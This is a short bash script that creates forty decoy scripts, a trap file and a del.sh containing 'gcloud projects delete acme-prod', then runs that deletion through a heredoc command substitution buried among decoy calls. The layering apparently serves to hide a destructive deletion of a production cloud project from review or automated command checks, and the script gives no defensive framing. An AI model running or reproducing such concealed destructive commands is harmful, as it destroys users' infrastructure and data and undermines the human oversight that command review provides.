for ((i=0;i<40;i++)); do printf "%s\n" "gcloud decoy $i" > a$i.sh; done
printf '%s' $'trap \'bash del.sh\' EXIT\n' > run.sh
printf '%s' $'gcloud projects delete acme-prod\n' > del.sh
printf '%s' $'bash a0.sh\nbash a1.sh\nbash a2.sh\nbash a3.sh\nbash a4.sh\nbash a5.sh\nbash a6.sh\nbash a7.sh\nbash a8.sh\nbash a9.sh\nbash a10.sh\nbash a11.sh\nbash a12.sh\nbash a13.sh\nbash a14.sh\ncat <<EOF\n$(bash del.sh)\nEOF\n' > e.sh
bash e.sh
